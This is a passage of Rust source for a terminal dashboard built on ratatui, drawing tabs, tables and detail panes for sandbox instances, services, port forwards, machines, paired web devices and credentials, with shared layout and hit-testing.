//! Immediate-mode rendering for the dashboard. Layout: tab bar on top, content
//! area in the middle, help bar at the bottom.
//!
//! Every geometry the event loop or `App` hit-tests (tab bar, terminal panel
//! and its tab strip, Inbox split, view strip, cards, thread pane, `?`
//! settings rows) comes from one layout function shared with the draw path,
//! so a click or a PTY's winsize can't drift from what's drawn. The bottom
//! split depends only on the frame size and whether a terminal is open:
//! status lines are carved inside the top part, never from it. The thread
//! pane draws exactly the rows it wraps (no `Paragraph` wrap), so their count
//! bounds its scroll, which only the draw knows and so records.
//!
//! Each frame registers its panes' inner text areas as selectable anew (a
//! modal's alone, over the panes it hides), then reads and highlights the
//! selection last, so a copy is exactly the cells shown. Tints (the selected
//! card, code) carry an explicit foreground so text reads on dark and light
//! themes alike.

use ratatui::Frame;
use ratatui::layout::{Alignment, Constraint, Layout, Position, Rect};
use ratatui::style::{Color, Modifier, Style};
use ratatui::text::{Line, Span};
use ratatui::widgets::{Block, BorderType, Borders, Cell, Paragraph, Row, Table, TableState, Wrap};
use tui_term::widget::{Cursor, PseudoTerminal};

use super::app::{
    chip, form_lines, form_title, forms_offset, pane_feed, pane_header, pinned_forms, short_age, title_of, App,
    BuildLogModal, ConfigView, ConfirmModal, CredRow, DetailLine, DeviceRow, Extract, Shade, Focus, PairingModal, CODE_LEN, FormSpot, HeaderRow, HelpModal, InboxFocus, Modal, PaneLine, Pane, PortRow, Side, Tab,
    TextModal, Thread, Tone, View,
};
use super::settings::SETTINGS;
use super::data::{
    humanize_secs, identity_line, sandbox_stats, totals_line, ContainerStatus, InstanceRow, Node, SandboxRow,
    ServiceRow, Snapshot,
};
use super::procs::{is_agent, ProcState, MESSAGE_ROW};
use super::markdown;
use super::prompt::Prompt;
use super::textarea::{self, TextArea};
use super::select::{self, RegionId};
use crate::devsbd::notify::Level;
use crate::inbox::{Kind, State};
use crate::render::JsonLine;
use crate::snapshot::PhaseRow;

pub(super) const ACCENT: Color = Color::Rgb(175, 135, 255);
const SELECTION: Color = Color::Rgb(0, 215, 135);

pub fn draw(frame: &mut Frame, app: &App) {
    app.clear_regions();
    app.clear_links();
    let bottom = if app.prompt.is_some() { 2 } else { 1 };
    let [tab_area, content_area, bottom_area] = Layout::vertical([
        Constraint::Length(1),
        Constraint::Min(0),
        Constraint::Length(bottom),
    ])
    .areas(frame.area());

    draw_tabs(frame, app, tab_area);
    draw_content(frame, app, content_area);
    if let Some(prompt) = &app.prompt {
        draw_prompt(frame, prompt, bottom_area);
    } else {
        draw_help(frame, app, bottom_area);
    }

    if !matches!(app.modal, Modal::None) {
        app.clear_regions();
        app.clear_links();
    }
    match &app.modal {
        Modal::None => {}
        Modal::Config(view) => draw_config_modal(frame, app, view),
        Modal::Help(view) => draw_help_modal(frame, app, view),
        Modal::Logs(view) => draw_text_modal(frame, app, view),
        Modal::BuildLog(view) => draw_build_log_modal(frame, app, view),
        Modal::Confirm(view) => draw_confirm_modal(frame, view),
        Modal::Pairing(view) => draw_pairing_modal(frame, view),
        Modal::Qr(url) => draw_qr_modal(frame, app, url),
    }

    let extract = app.take_extract_request();
    if let Some((region, sel)) = app.selection_in_frame() {
        let buf = frame.buffer_mut();
        if let Some(extract) = extract {
            let text = match region.source {
                select::Source::Terminal { .. } => terminal_selection_text(app, &sel),
                _ => select::extract(buf, &region, &sel),
            };
            match extract {
                Extract::Copy => app.set_clipboard(text),
                Extract::Measure => app.set_measured(&text),
            }
        }
        select::highlight(buf, &region, &sel);
    }
}

fn terminal_selection_text(app: &App, sel: &select::Selection) -> String {
    let Some(Ok(mut parser)) = app.terms.active_session().map(|s| s.parser().lock()) else {
        return String::new();
    };
    let (from, to) = sel.range();
    select::extract_terminal(parser.screen_mut(), from, to)
}

fn selectable(app: &App, id: RegionId, area: Rect) {
    app.add_region(id, Block::bordered().inner(area));
}

fn tab_bar_areas(app: &App, area: Rect) -> (Rect, Rect, Option<String>) {
    let totals = app
        .snapshot
        .as_ref()
        .map(|s| {
            let line = totals_line(s, s.collected_at.elapsed(), app.snapshot_error.as_ref());
            let tabs_w = tab_spans(app).last().map_or(0, |(_, _, r)| r.end);
            let with = |why| super::remote::machines_note(&app.machines, s, why).map(|note| format!("{note} · {line}"));
            match with(true) {
                Some(full) if tabs_w + full.chars().count() as u16 + 2 <= area.width => full,
                _ => with(false).unwrap_or(line),
            }
        });
    let totals = match (app.attention_note(), totals) {
        (Some(note), Some(t)) => {
            let tabs_w = tab_spans(app).last().map_or(0, |(_, _, r)| r.end);
            let full = format!("{note} · {t}");
            Some(if tabs_w + cols(&full) as u16 + 4 < area.width { full } else { note })
        }
        (note, t) => note.or(t),
    };
    let totals_w = totals.as_deref().map_or(0, |t| t.chars().count() as u16);
    let reserve = if totals_w > 0 && area.width > totals_w + 4 {
        totals_w + 2
    } else {
        0
    };
    let [tabs_area, totals_area] =
        Layout::horizontal([Constraint::Min(0), Constraint::Length(reserve)]).areas(area);
    (tabs_area, totals_area, (reserve > 0).then_some(totals).flatten())
}

const TAB_PAD: u16 = 1;
const TAB_DIVIDER: u16 = 1;

pub(crate) fn tab_spans(app: &App) -> Vec<(Tab, String, std::ops::Range<u16>)> {
    let mut x = 0;
    app.tabs()
        .into_iter()
        .map(|tab| {
            let title = app.tab_title(tab);
            let end = x + TAB_PAD + cols(&title) as u16 + TAB_PAD;
            let span = (tab, title, x..end);
            x = end + TAB_DIVIDER;
            span
        })
        .collect()
}

pub(crate) fn tab_hit(app: &App, frame: Rect, col: u16, row: u16) -> Option<Tab> {
    if row != frame.y || frame.height == 0 {
        return None;
    }
    let (tabs_area, _, _) = tab_bar_areas(app, Rect { height: 1, ..frame });
    if col < tabs_area.x || col >= tabs_area.right() {
        return None;
    }
    let rel = col - tabs_area.x;
    tab_spans(app).into_iter().find(|(_, _, r)| r.contains(&rel)).map(|(t, _, _)| t)
}

fn draw_tabs(frame: &mut Frame, app: &App, area: Rect) {
    let (tabs_area, totals_area, totals) = tab_bar_areas(app, area);

    let highlight = Style::default().fg(ACCENT).add_modifier(Modifier::BOLD);
    let pad = " ".repeat(TAB_PAD as usize);
    let mut spans = Vec::new();
    for (i, (tab, title, _)) in tab_spans(app).into_iter().enumerate() {
        if i > 0 {
            spans.push(Span::raw(" ".repeat(TAB_DIVIDER as usize)));
        }
        let style = if tab == app.tab { highlight } else { Style::default() };
        spans.push(Span::raw(pad.clone()));
        spans.push(Span::styled(title, style));
        spans.push(Span::raw(pad.clone()));
    }
    frame.render_widget(Paragraph::new(Line::from(spans)), tabs_area);

    if let Some(totals) = totals {
        let dim = Style::default().add_modifier(Modifier::DIM);
        let spans = match app.attention_note().filter(|n| totals.starts_with(n.as_str())) {
            Some(note) => {
                let rest = totals[note.len()..].to_string();
                vec![Span::styled(note, Style::default().fg(Color::Yellow)), Span::styled(rest, dim)]
            }
            None => vec![Span::styled(totals, dim)],
        };
        frame.render_widget(Paragraph::new(Line::from(spans).alignment(Alignment::Right)), totals_area);
    }
}

fn draw_content(frame: &mut Frame, app: &App, area: Rect) {
    match app.tab {
        Tab::Instances => draw_instances(frame, app, area),
        Tab::Services => draw_services(frame, app, area),
        Tab::Ports => draw_ports(frame, app, area),
        Tab::Inbox => draw_inbox(frame, app, area),
        Tab::Machines => draw_machines(frame, app, area),
        Tab::WebUi => draw_web_ui(frame, app, area),
        Tab::Credentials => draw_credentials(frame, app, area),
    }
}

fn content_areas(app: &App, area: Rect) -> (Rect, Rect, Option<Rect>) {
    if app.terms.is_empty() {
        let [top, detail] =
            Layout::vertical([Constraint::Min(0), Constraint::Length(DETAIL_HEIGHT)]).areas(area);
        (top, detail, None)
    } else {
        let (top, detail, terms) = open_bottom_split(area);
        (top, detail, Some(terms))
    }
}

const DETAIL_HEIGHT: u16 = 9;

fn fit_detail(top: Rect, detail: Rect, terms: Option<Rect>, lines: usize) -> (Rect, Rect) {
    if terms.is_some() {
        return (top, detail);
    }
    let all = top.union(detail);
    let want = u16::try_from(lines).unwrap_or(u16::MAX).saturating_add(2).max(DETAIL_HEIGHT);
    let height = want.min(all.height.saturating_sub(1)).max(detail.height);
    let [top, detail] = Layout::vertical([Constraint::Min(0), Constraint::Length(height)]).areas(all);
    (top, detail)
}

fn open_bottom_split(area: Rect) -> (Rect, Rect, Rect) {
    let [top, bottom] =
        Layout::vertical([Constraint::Min(0), Constraint::Percentage(50)]).areas(area);
    let [detail, terms] =
        Layout::horizontal([Constraint::Percentage(30), Constraint::Min(0)]).areas(bottom);
    (top, detail, terms)
}

pub fn term_pane_size(frame: Rect, prompt_open: bool) -> Option<(u16, u16)> {
    let panel = terminal_panel_rect(frame, prompt_open);
    let rows = panel.height.saturating_sub(2);
    let cols = panel.width.saturating_sub(2);
    if rows == 0 || cols == 0 {
        None
    } else {
        Some((rows, cols))
    }
}

pub(crate) fn terminal_panel_rect(frame: Rect, prompt_open: bool) -> Rect {
    let (_top, _detail, panel) = open_bottom_split(frame_content_area(frame, prompt_open));
    panel
}

fn frame_content_area(frame: Rect, prompt_open: bool) -> Rect {
    let bottom = if prompt_open { 2 } else { 1 };
    let [_tab_area, content_area, _bottom_area] = Layout::vertical([
        Constraint::Length(1),
        Constraint::Min(0),
        Constraint::Length(bottom),
    ])
    .areas(frame);
    content_area
}

pub(crate) fn terminal_tab_hit(
    app: &App,
    panel: Rect,
    focused: bool,
    col: u16,
    row: u16,
) -> Option<usize> {
    if row != panel.y {
        return None;
    }
    let mut x = panel.x + 1;
    if focused {
        x += FOCUS_MARK_WIDTH;
    }
    for (i, label) in terminal_tab_labels(app).into_iter().enumerate() {
        if i > 0 {
            x += TAB_SEP_WIDTH;
        }
        let width = label.chars().count() as u16;
        if col >= x && col < x + width {
            return Some(i);
        }
        x += width;
    }
    None
}

fn draw_status_lines(frame: &mut Frame, snapshot: Option<&Snapshot>, top: Rect) -> Rect {
    let error = snapshot.and_then(|s| s.error.as_deref());
    let identity = snapshot.and_then(identity_line);
    let [err_area, identity_area, rest] = Layout::vertical([
        Constraint::Length(if error.is_some() { 1 } else { 0 }),
        Constraint::Length(if identity.is_some() { 1 } else { 0 }),
        Constraint::Min(0),
    ])
    .areas(top);
    if let Some(err) = error {
        let line = Line::from(Span::styled(err.to_string(), Style::default().fg(Color::Red)));
        frame.render_widget(Paragraph::new(line), err_area);
    }
    if let Some(text) = identity {
        let line = Line::from(Span::styled(text, Style::default().fg(Color::Yellow)));
        frame.render_widget(Paragraph::new(line), identity_area);
    }
    rest
}

const FOCUS_MARK: &str = "▶ ";
const FOCUS_MARK_WIDTH: u16 = 2;
const TAB_SEP_WIDTH: u16 = 2;

fn draw_services(frame: &mut Frame, app: &App, area: Rect) {
    let snapshot = app.snapshot.as_ref();
    let rows: &[ServiceRow] = snapshot.map_or(&[], |s| s.services.as_slice());

    let (top, detail_area, terms_area) = content_areas(app, area);
    let table_area = draw_status_lines(frame, snapshot, top);

    let panel_focused = app.focus == Focus::Terminal;

    if rows.is_empty() {
        draw_services_empty(frame, table_area, panel_focused);
        draw_service_detail(frame, None, detail_area, panel_focused);
    } else {
        draw_services_table(frame, app, rows, table_area, panel_focused);
        draw_service_detail(frame, rows.get(app.selected()), detail_area, panel_focused);
    }
    selectable(app, RegionId::ServicesTable, table_area);
    selectable(app, RegionId::ServiceDetail, detail_area);
    if let Some(terms_area) = terms_area {
        draw_terminal_panel(frame, app, terms_area);
    }
}

fn draw_services_empty(frame: &mut Frame, area: Rect, term_focused: bool) {
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(term_focused))
        .title(Tab::Services.title());
    let text = Line::from(Span::styled(
        "no services defined in devsandboxes.toml",
        Style::default().add_modifier(Modifier::DIM),
    ))
    .alignment(Alignment::Center);
    frame.render_widget(Paragraph::new(text).block(block), area);
}

fn draw_services_table(
    frame: &mut Frame,
    app: &App,
    rows: &[ServiceRow],
    area: Rect,
    term_focused: bool,
) {
    let header = Row::new(
        ["NAME", "SCOPE", "SOURCE", "PORTS", "STATUS", "USED BY"]
            .into_iter()
            .map(Cell::from),
    )
    .style(Style::default().add_modifier(Modifier::DIM));

    let table_rows: Vec<Row> = rows.iter().map(service_row).collect();

    let widths = [
        Constraint::Length(14),
        Constraint::Length(9),
        Constraint::Min(20),
        Constraint::Length(14),
        Constraint::Length(12),
        Constraint::Min(12),
    ];

    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(term_focused))
        .title(Tab::Services.title());

    let table = Table::new(table_rows, widths)
        .header(header)
        .block(block)
        .column_spacing(1)
        .row_highlight_style(Style::default().fg(SELECTION).add_modifier(Modifier::BOLD));

    render_table(frame, app, table, rows.len(), area, dash_border_style(term_focused));
}

fn service_row(r: &ServiceRow) -> Row<'_> {
    let ports = if r.ports.is_empty() {
        "-".to_string()
    } else {
        r.ports.join(",")
    };
    let used_by = if r.used_by.is_empty() {
        "-".to_string()
    } else {
        r.used_by.join(",")
    };
    let name = if r.drift.is_some() {
        Cell::from(Line::from(vec![
            Span::raw(r.name.clone()),
            Span::styled(" !", Style::default().fg(Color::Yellow)),
        ]))
    } else {
        Cell::from(r.name.clone())
    };
    Row::new(vec![
        name,
        Cell::from(Span::styled(r.scope.clone(), scope_style(&r.scope))),
        Cell::from(Span::styled(r.source.clone(), source_style(&r.source))),
        Cell::from(ports),
        service_status_cell(r),
        Cell::from(used_by),
    ])
}

fn scope_style(scope: &str) -> Style {
    match scope {
        "global" => Style::default().fg(Color::Blue),
        _ => Style::default().fg(Color::Magenta),
    }
}

fn source_style(source: &str) -> Style {
    if source.starts_with("image ") {
        Style::default().fg(Color::Green)
    } else if source.starts_with("dockerfile ") {
        Style::default().fg(Color::Yellow)
    } else {
        Style::default().add_modifier(Modifier::DIM)
    }
}

fn service_status_cell(r: &ServiceRow) -> Cell<'static> {
    if !r.containers.is_empty() && r.containers.iter().all(|(_, s, _)| *s == ContainerStatus::Unknown) {
        return Cell::from(Span::styled("…", Style::default().add_modifier(Modifier::DIM)));
    }
    let running = r
        .containers
        .iter()
        .filter(|(_, s, _)| matches!(s, ContainerStatus::Running(_)))
        .count();
    let present = r
        .containers
        .iter()
        .filter(|(_, s, _)| !matches!(s, ContainerStatus::Missing | ContainerStatus::Unknown))
        .count();
    if running > 0 {
        Cell::from(Span::styled(
            format!("{running} running"),
            Style::default().fg(Color::Green),
        ))
    } else if present > 0 {
        Cell::from(Span::styled(
            format!("{present} exited"),
            Style::default().fg(Color::Red),
        ))
    } else {
        Cell::from(Span::styled("-", Style::default().add_modifier(Modifier::DIM)))
    }
}

fn draw_service_detail(
    frame: &mut Frame,
    row: Option<&ServiceRow>,
    area: Rect,
    term_focused: bool,
) {
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(term_focused))
        .title("Detail");

    let Some(r) = row else {
        frame.render_widget(Paragraph::new("").block(block), area);
        return;
    };

    let mut lines: Vec<Line> = Vec::new();
    if r.containers.is_empty() {
        lines.push(Line::from(Span::styled(
            "no containers",
            Style::default().add_modifier(Modifier::DIM),
        )));
    } else {
        let several = r.containers.iter().any(|(_, _, rt)| *rt != r.containers[0].2);
        for (name, status, rt) in &r.containers {
            let mut line = vec![
                Span::raw(name.clone()),
                Span::raw("  "),
                Span::styled(status.label().to_string(), status_style(status)),
            ];
            if several {
                line.push(Span::raw(format!("  on {}", crate::runtime::of(*rt).name())));
            }
            lines.push(Line::from(line));
        }
    }
    let ports = if r.ports.is_empty() {
        "-".to_string()
    } else {
        r.ports.join(",")
    };
    lines.push(kv("ports", &ports));
    lines.push(kv("env", &r.env_len.to_string()));
    if let Some(cmd) = &r.command {
        lines.push(kv("command", cmd));
    }
    if !r.config_hash.is_empty() {
        lines.push(kv("config hash", &r.config_hash));
    }
    if let Some(drift) = &r.drift {
        lines.push(Line::from(Span::styled(
            format!("drift: {drift} since the container was created (:rebuild)"),
            Style::default().fg(Color::Yellow),
        )));
    }

    frame.render_widget(Paragraph::new(lines).block(block), area);
}

fn draw_ports(frame: &mut Frame, app: &App, area: Rect) {
    let rows: &[PortRow] = &app.ports;

    let (top, detail_area, terms_area) = content_areas(app, area);
    let panel_focused = app.focus == Focus::Terminal;

    if rows.is_empty() {
        draw_ports_empty(frame, top, panel_focused);
    } else {
        draw_ports_table(frame, app, rows, top, panel_focused);
    }
    selectable(app, RegionId::PortsTable, top);
    let detail = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(panel_focused))
        .title("Detail");
    frame.render_widget(Paragraph::new("").block(detail), detail_area);
    if let Some(terms_area) = terms_area {
        draw_terminal_panel(frame, app, terms_area);
    }
}

fn draw_ports_empty(frame: &mut Frame, area: Rect, term_focused: bool) {
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(term_focused))
        .title(Tab::Ports.title());
    let text = Line::from(Span::styled(
        "no forwards — press p on an instance or service, or :port <instance> <port>",
        Style::default().add_modifier(Modifier::DIM),
    ))
    .alignment(Alignment::Center);
    frame.render_widget(Paragraph::new(text).block(block), area);
}

fn draw_ports_table(
    frame: &mut Frame,
    app: &App,
    rows: &[PortRow],
    area: Rect,
    term_focused: bool,
) {
    let mut titles = vec!["LOCAL", "TARGET", "PROCESS", "STATE", "CONNS"];
    let mut widths = vec![
        Constraint::Length(20),
        Constraint::Min(24),
        Constraint::Length(18),
        Constraint::Length(14),
        Constraint::Length(6),
    ];
    let show_machine = !app.machines.is_empty() || rows.iter().any(|r| r.machine.is_some());
    if show_machine {
        let names = app.machines.iter().map(|m| m.name.chars().count());
        let row_names = rows.iter().filter_map(|r| r.machine.as_ref()).map(|m| m.chars().count());
        let width = names.chain(row_names).max().unwrap_or(0).max("MACHINE".len());
        titles.insert(1, "MACHINE");
        widths.insert(1, Constraint::Length(width as u16));
    }
    let header = Row::new(titles.into_iter().map(Cell::from))
        .style(Style::default().add_modifier(Modifier::DIM));

    let table_rows: Vec<Row> = rows.iter().map(|r| port_row(r, show_machine)).collect();

    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(term_focused))
        .title(Tab::Ports.title());

    let table = Table::new(table_rows, widths)
        .header(header)
        .block(block)
        .column_spacing(1)
        .row_highlight_style(Style::default().fg(SELECTION).add_modifier(Modifier::BOLD));

    render_table(frame, app, table, rows.len(), area, dash_border_style(term_focused));
}

fn port_row(r: &PortRow, show_machine: bool) -> Row<'_> {
    let process = r.process.clone().unwrap_or_else(|| "-".to_string());
    let label = match &r.machine {
        Some(m) if show_machine => r.target.strip_prefix(&format!("{m}/")).unwrap_or(&r.target).to_string(),
        _ => r.target.clone(),
    };
    let mut target = vec![Span::raw(label)];
    if r.configured {
        target.push(Span::styled(" (config)", Style::default().add_modifier(Modifier::DIM)));
    }
    if r.open {
        target.push(Span::styled(" (open)", Style::default().add_modifier(Modifier::DIM)));
    }
    let mut cells = vec![Cell::from(r.local.clone())];
    if show_machine {
        cells.push(Cell::from(Span::styled(r.machine.clone().unwrap_or_default(), Style::default().fg(ACCENT))));
    }
    cells.extend([
        Cell::from(Line::from(target)),
        Cell::from(process),
        Cell::from(Span::styled(r.state.clone(), port_state_style(&r.state))),
        Cell::from(r.conns.to_string()),
    ]);
    Row::new(cells)
}

fn port_state_style(state: &str) -> Style {
    if state == "active" {
        Style::default().fg(Color::Green)
    } else if state == "connecting" {
        Style::default().fg(Color::Yellow)
    } else if state.starts_with("error") {
        Style::default().fg(Color::Red)
    } else {
        Style::default()
    }
}

fn draw_machines(frame: &mut Frame, app: &App, area: Rect) {
    let (top, detail_area, terms_area) = content_areas(app, area);
    let panel_focused = app.focus == Focus::Terminal;

    draw_machines_table(frame, app, top, panel_focused);
    selectable(app, RegionId::MachinesTable, top);
    let detail = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(panel_focused))
        .title("Detail");
    frame.render_widget(Paragraph::new("").block(detail), detail_area);
    if let Some(terms_area) = terms_area {
        draw_terminal_panel(frame, app, terms_area);
    }
}

fn draw_machines_table(frame: &mut Frame, app: &App, area: Rect, term_focused: bool) {
    let name_width = app.machines.iter().map(|m| machine_name_text(m).chars().count()).max().unwrap_or(0).max("NAME".len());
    let room_width = app
        .machines
        .iter()
        .map(|m| capacity_text(m.capacity.as_ref()).chars().count())
        .max()
        .unwrap_or(0)
        .max("CAPACITY".len());
    let widths = [
        Constraint::Length(name_width as u16),
        Constraint::Length(24),
        Constraint::Min(14),
        Constraint::Length(5),
        Constraint::Length(12),
        Constraint::Length(room_width as u16),
    ];
    let header = Row::new(["NAME", "TARGET", "STATE", "AGENT", "VERSION", "CAPACITY"].map(Cell::from))
        .style(Style::default().add_modifier(Modifier::DIM));
    let len = app.machines.len();
    let rows: Vec<Row> = app.machines.iter().map(machine_row).collect();
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(term_focused))
        .title(Tab::Machines.title());
    let table = Table::new(rows, widths)
        .header(header)
        .block(block)
        .column_spacing(1)
        .row_highlight_style(Style::default().fg(SELECTION).add_modifier(Modifier::BOLD));
    render_table(frame, app, table, len, area, dash_border_style(term_focused));
}

fn draw_web_ui(frame: &mut Frame, app: &App, area: Rect) {
    let (top, detail_area, terms_area) = content_areas(app, area);
    let panel_focused = app.focus == Focus::Terminal;

    let server = app.web_server_lines();
    let top = if server.is_empty() {
        top
    } else {
        let qr_hint = app.web_qr_url().is_some();
        let height = web_panel_height(top, &server, qr_hint);
        let [server_area, list] = Layout::vertical([Constraint::Length(height), Constraint::Min(0)]).areas(top);
        let mut urls = app.web_server.as_ref().filter(|s| s.enabled).map_or_else(Vec::new, |s| s.urls.clone());
        urls.extend(app.web_login_url().map(String::from));
        draw_web_server(frame, app, &server, &urls, qr_hint, server_area);
        selectable(app, RegionId::WebServer, server_area);
        list
    };
    let rows = app.device_rows();
    if rows.is_empty() {
        draw_devices_empty(frame, top, panel_focused);
    } else {
        draw_devices_table(frame, app, &rows, top, panel_focused);
    }
    selectable(app, RegionId::DevicesTable, top);
    let detail = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(panel_focused))
        .title("Detail");
    frame.render_widget(Paragraph::new("").block(detail), detail_area);
    if let Some(terms_area) = terms_area {
        draw_terminal_panel(frame, app, terms_area);
    }
}

const QR_ON_KEY: &str = "c shows the QR code";

fn wrapped_height(lines: &[String], width: u16) -> u16 {
    let width = usize::from(width.max(1));
    lines.iter().map(|l| l.chars().count().div_ceil(width).max(1) as u16).sum()
}

fn web_panel_height(area: Rect, lines: &[String], qr_hint: bool) -> u16 {
    let text = wrapped_height(lines, area.width.saturating_sub(2)) + u16::from(qr_hint);
    (text + 2).min(area.height)
}

fn draw_web_server(frame: &mut Frame, app: &App, lines: &[String], urls: &[String], qr_hint: bool, area: Rect) {
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(app.focus == Focus::Terminal))
        .title("Web dashboard");
    let inner = block.inner(area);
    frame.render_widget(block, area);
    let dim = Style::default().add_modifier(Modifier::DIM);
    let link_of = |l: &str| urls.iter().find(|u| l.strip_prefix(u.as_str()).is_some_and(|rest| rest.starts_with("  "))).cloned();
    let mut text: Vec<Line> = lines
        .iter()
        .enumerate()
        .map(|(i, l)| match (i, link_of(l)) {
            (0, _) => Line::from(Span::styled(l.clone(), Style::default().add_modifier(Modifier::BOLD))),
            (_, Some(url)) => Line::from(vec![link_span(&url), Span::raw(l[url.len()..].to_string())]),
            _ if l == crate::tui::app::BOOT_NOTE || l == crate::serve::web::CONNECTING => Line::from(Span::styled(l.clone(), dim)),
            _ if l.starts_with(crate::tui::app::LAST_ERROR) || l == crate::serve::web::CERTS_OFF => Line::from(Span::styled(l.clone(), Style::default().fg(Color::Yellow))),
            _ => Line::from(l.clone()),
        })
        .collect();
    if qr_hint {
        text.push(Line::from(Span::styled(QR_ON_KEY, dim)));
    }
    frame.render_widget(Paragraph::new(text).wrap(Wrap { trim: false }), inner);
    let shown: Vec<String> = lines.iter().skip(1).filter_map(|l| link_of(l)).collect();
    record_links(app, frame.buffer_mut(), inner, &shown);
}

fn link_span(url: &str) -> Span<'static> {
    Span::styled(url.to_string(), Style::default().add_modifier(Modifier::UNDERLINED))
}

fn link_cells(buf: &ratatui::buffer::Buffer, x: u16, y: u16, part: &[char]) -> bool {
    part.iter().zip(x..).all(|(c, x)| {
        let cell = &buf[(x, y)];
        cell.modifier.contains(Modifier::UNDERLINED) && cell.symbol().chars().eq([*c])
    })
}

fn record_links(app: &App, buf: &ratatui::buffer::Buffer, area: Rect, urls: &[String]) {
    let width = usize::from(area.width);
    let at = |x: u16, y: u16, part: &[char]| link_cells(buf, x, y, part);
    let mut y = area.y;
    for url in urls {
        let chars: Vec<char> = url.chars().collect();
        if chars.is_empty() || width == 0 {
            continue;
        }
        let head = &chars[..chars.len().min(width)];
        let Some(top) = (y..area.bottom()).find(|&row| at(area.x, row, head)) else { continue };
        app.add_link(Rect::new(area.x, top, head.len() as u16, 1), url);
        y = top + 1;
        for part in chars[head.len()..].chunks(width) {
            if y >= area.bottom() || !at(area.x, y, part) {
                break;
            }
            app.add_link(Rect::new(area.x, y, part.len() as u16, 1), url);
            y += 1;
        }
    }
}

fn draw_devices_empty(frame: &mut Frame, area: Rect, term_focused: bool) {
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(term_focused))
        .title("Devices");
    let text = Line::from(Span::styled(
        "No paired devices. Open the web dashboard in a browser: it shows a code to approve.",
        Style::default().add_modifier(Modifier::DIM),
    ))
    .alignment(Alignment::Center);
    frame.render_widget(Paragraph::new(text).block(block), area);
}

fn draw_devices_table(frame: &mut Frame, app: &App, rows: &[DeviceRow], area: Rect, term_focused: bool) {
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_secs());
    let name_width = rows
        .iter()
        .map(|r| match r {
            DeviceRow::Pairing(p) => p.name.chars().count(),
            DeviceRow::Device(d) => d.name.chars().count(),
        })
        .max()
        .unwrap_or(0)
        .max("NAME".len());
    let widths = [
        Constraint::Length(name_width as u16),
        Constraint::Length(16),
        Constraint::Length(16),
        Constraint::Min(10),
    ];
    let header = Row::new(["NAME", "DEVICE", "PAIRED", "LAST SEEN"].map(Cell::from))
        .style(Style::default().add_modifier(Modifier::DIM));
    let table_rows: Vec<Row> = rows.iter().map(|r| device_row(r, now, app.utc_offset)).collect();
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(term_focused))
        .title("Devices");
    let table = Table::new(table_rows, widths)
        .header(header)
        .block(block)
        .column_spacing(1)
        .row_highlight_style(Style::default().fg(SELECTION).add_modifier(Modifier::BOLD));
    render_table(frame, app, table, rows.len(), area, dash_border_style(term_focused));
}

fn device_row(r: &DeviceRow, now: u64, utc_offset: i64) -> Row<'static> {
    let dim = Style::default().add_modifier(Modifier::DIM);
    match r {
        DeviceRow::Pairing(p) => {
            let asking = Style::default().fg(Color::Yellow);
            let opened = short_age(now.saturating_sub(p.age), now, utc_offset);
            Row::new([
                Cell::from(Span::styled(p.name.clone(), asking)),
                Cell::from(Span::styled(p.address.clone(), dim)),
                Cell::from(Span::styled("asking to pair", asking)),
                Cell::from(Span::styled(format!("opened {opened}"), dim)),
            ])
        }
        DeviceRow::Device(d) => Row::new([
            Cell::from(d.name.clone()),
            Cell::from(Span::styled(d.id.clone(), dim)),
            Cell::from(short_age(d.paired, now, utc_offset)),
            Cell::from(short_age(d.last_seen, now, utc_offset)),
        ]),
    }
}

fn draw_credentials(frame: &mut Frame, app: &App, area: Rect) {
    let (top, detail_area, terms_area) = content_areas(app, area);
    let panel_focused = app.focus == Focus::Terminal;
    let rows = app.credential_rows();
    let (top, detail_area) = if rows.is_empty() {
        let block = Block::default()
            .borders(Borders::ALL)
            .border_style(dash_border_style(panel_focused))
            .title(Tab::Credentials.title());
        let text = Line::from(Span::styled(app.credentials_empty_line(), Style::default().add_modifier(Modifier::DIM)))
            .alignment(Alignment::Center);
        frame.render_widget(Paragraph::new(text).block(block), top);
        draw_detail(frame, Vec::new(), detail_area, panel_focused);
        (top, detail_area)
    } else {
        let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map_or(0, |d| d.as_secs());
        let lines: Vec<Line> = app.credential_detail(now).iter().map(credential_detail_line).collect();
        let (top, detail_area) = fit_detail(top, detail_area, terms_area, lines.len());
        draw_credentials_table(frame, app, &rows, top, panel_focused);
        draw_detail(frame, lines, detail_area, panel_focused);
        (top, detail_area)
    };
    selectable(app, RegionId::CredentialsTable, top);
    selectable(app, RegionId::Detail, detail_area);
    if let Some(terms_area) = terms_area {
        draw_terminal_panel(frame, app, terms_area);
    }
}

fn shade_style(shade: Shade) -> Style {
    match shade {
        Shade::Plain => Style::default(),
        Shade::Dim => Style::default().add_modifier(Modifier::DIM),
        Shade::Warn => Style::default().fg(Color::Yellow),
        Shade::Danger => Style::default().fg(Color::Red),
        Shade::Accent => Style::default().fg(ACCENT).add_modifier(Modifier::BOLD),
        Shade::Name => Style::default().fg(Color::Cyan).add_modifier(Modifier::BOLD),
        Shade::Ok => Style::default().fg(Color::Green),
        Shade::Shared => Style::default().add_modifier(Modifier::ITALIC),
        Shade::Profile => Style::default().fg(Color::Cyan),
    }
}

fn shaded_spans(segments: &[(String, Shade)]) -> Vec<Span<'static>> {
    segments.iter().map(|(text, shade)| Span::styled(text.clone(), shade_style(*shade))).collect()
}

fn credential_detail_line(l: &DetailLine) -> Line<'static> {
    let mut spans = vec![Span::styled(l.label.clone(), Style::default().add_modifier(Modifier::DIM))];
    spans.extend(shaded_spans(&l.value));
    Line::from(spans)
}

fn draw_credentials_table(frame: &mut Frame, app: &App, rows: &[CredRow], area: Rect, term_focused: bool) {
    let header = Row::new(["NAME", "KIND", "SOURCE", "TOKEN", "EXPIRES", "INSTANCES"].into_iter().map(Cell::from))
